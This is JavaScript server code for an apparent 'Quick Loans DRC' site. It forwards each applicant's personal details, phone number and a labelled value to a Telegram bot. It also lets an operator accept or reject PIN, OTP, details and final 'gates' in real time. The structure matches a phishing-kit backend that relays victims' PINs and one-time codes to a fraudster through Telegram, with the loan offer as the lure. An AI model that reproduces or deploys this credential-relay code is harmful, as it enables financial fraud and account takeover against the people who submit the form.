async function sendTelegramGatePrompt(sessionId, gateKey, stageName, payload, valueLabel, valueText, gate) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID || typeof fetch !== "function") {
    console.warn("Telegram skipped: missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID");
    return;
  }

  const lines = [
    `Quick Loans DRC - ${stageName || "Update"}`,
    `Session: ${sessionId || "—"}`,
    `Name: ${payload?.fullName || "—"}`,
    `City: ${payload?.city || "—"}`,
    `Job: ${payload?.occupation || "—"}`,
    `Phone: ${payload?.phone || "—"}`,
    `${valueLabel || "Value"}: ${valueText || "—"}`,
    `Loan: ${payload?.loanType || "—"} · ${payload?.amount || 0} ${payload?.currency || ""} · ${payload?.months || 0} mo`,
    `Interest: ${payload?.interest || 0} ${payload?.currency || ""} · Total: ${payload?.total || 0} ${payload?.currency || ""}`,
  ].filter(Boolean);

  const text = lines.join("\n").trim() || "Quick Loans DRC notification";

  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    reply_markup: {
      inline_keyboard: [
        [
          { text: "Accept", callback_data: `accept:${sessionId}:${gateKey}:${gate.attempt}` },
          { text: "Reject", callback_data: `reject:${sessionId}:${gateKey}:${gate.attempt}` },
        ],
      ],
    },
  };

  console.log("Sending Telegram:", JSON.stringify({ chat_id: body.chat_id, text: body.text }));

  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });

  if (!res.ok) {
    console.error("Telegram sendMessage failed:", res.status, await res.text());
  }
}

async function answerTelegramCallback(callbackQueryId, text) {
  if (!TELEGRAM_BOT_TOKEN || typeof fetch !== "function") {
    return;
  }
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      callback_query_id: callbackQueryId,
      text,
    }),
  });
  if (!res.ok) {
    console.error("Telegram answerCallbackQuery failed:", res.status, await res.text());
  }
}

function resolveGateFromParts(action, sessionId, gateKey, attemptStr) {
  const session = sessions.get(String(sessionId));
  if (!session) {
    return { ok: false, reason: "Session not found" };
  }

  const validKeys = ["pinGate", "otpGate", "detailsGate", "finalGate"];
  const candidates = validKeys.map((k) => session[k]);
  let chosenGate = validKeys.includes(gateKey) ? session[gateKey] : null;

  if (!chosenGate) {
    const targetAttempt = Number(attemptStr);
    chosenGate =
      candidates.find((g) => g.decision === "pending" && g.attempt > 0) ||
      (Number.isFinite(targetAttempt) ? candidates.find((g) => g.attempt === targetAttempt) : null) ||
      session.pinGate;
  }

  if (action === "accept") {
    chosenGate.decision = "accepted";
    return { ok: true, reason: "Accepted" };
  }
  if (action === "reject") {
    chosenGate.decision = "rejected";
    return { ok: true, reason: "Rejected" };
  }
  return { ok: false, reason: "Unknown action" };
}

app.post("/api/telegram/webhook", async (req, res) => {
  const cq = req.body && req.body.callback_query;
  if (cq && typeof cq.data === "string") {
    const parts = cq.data.split(":");
    const [action, sessionId] = parts;
    const gateKey = parts.length === 4 ? parts[2] : "";
    const attemptStr = parts.length === 4 ? parts[3] : parts[2];
    const result = resolveGateFromParts(action, sessionId, gateKey, attemptStr);
    console.log("Telegram callback:", cq.data, "->", result);
    await answerTelegramCallback(cq.id, result.reason);
  }
  res.json({ ok: true });
});
